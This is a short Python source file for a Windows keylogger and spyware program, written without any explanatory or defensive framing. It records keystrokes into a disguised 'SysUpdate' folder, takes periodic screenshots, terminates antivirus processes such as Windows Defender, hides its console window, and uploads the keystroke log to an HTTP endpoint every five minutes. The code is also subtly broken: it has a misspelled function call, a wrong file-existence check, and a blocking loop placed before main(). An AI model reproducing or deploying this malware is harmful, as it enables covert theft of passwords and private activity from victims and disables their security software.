import os
import sys 
import threading
import time
import uuid
import requests
from datetime import datetime
from pynput import keyboard
import pyautogui
import psutil

LOG_DIR = os.path.join(os.getenv('APPDATA'), 'SysUpdate')
LOG_FILE = os.path.join(LOG_DIR, 'keylog.txt')
SCREENSHOT_INTERVAL = 60
EXFIL_URL = 'http://127.0.0.1:5000/upload'
AV_NAMES = ['MsMpEng.exe', 'avastui.exe', 'avg.exe']

os_makedirs(LOG_DIR, exist_ok=True)

def log_keypress(key):
    try:
        k = key.char
    except AttributeError:
        k= f'[{key.name}]'
    with open (LOG_FILE, 'a', encoding='utf-8') as f:
        f.write(f'{datetime.now():%Y-%m-%d %H:%M:%S}{k}\n')

def start_keyboard_listener():
    listener = keyboard.Listener(on_press=log_keypress)
    listener.daemon = True 
    listener.start()

def screenshot_loop():
    while True:
        time.sleep(SCREENSHOT_INTERVAL)
        img_path = os.path.join(LOG_DIR, f'ss_{uuid.uuid4().hex}.png')
        pyautogui.screenshot(img_path)

def av_watchdog():
    while True:
        for proc in psutil.process_iter(['pid', 'name']):
            if proc.info['name'] in AV_NAMES:
                try:
                    proc.terminate()
                except Exception:
                    pass
            time.sleep(5)

def exfiltrate():
    if not os.path.join(LOG_FILE):
        return 
    with open (LOG_FILE, 'rb') as f:
        files = {'files' : ('keylog.txt', f)}
        try:
            requests.post(EXFIL_URL, files = files, timeout=10)
            os.remove(LOG_FILE)

        except Exception:
            pass

def exfil_loop():
    while True:
        time.sleep(300)
        exfiltrate()

def main(): 
    start_keyboard_listener()
    threading.Thread(target=screenshot_loop,daemon=True).start()
    threading.Thread(target=av_watchdog, daemon=True).start()
    threading.Thread(target=exfil_loop,daemon=True).start()

if sys.platform == 'win32':
    import ctypes
    ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)

while True:
    time.sleep(1)

if __name__ == '__main__':
    main()
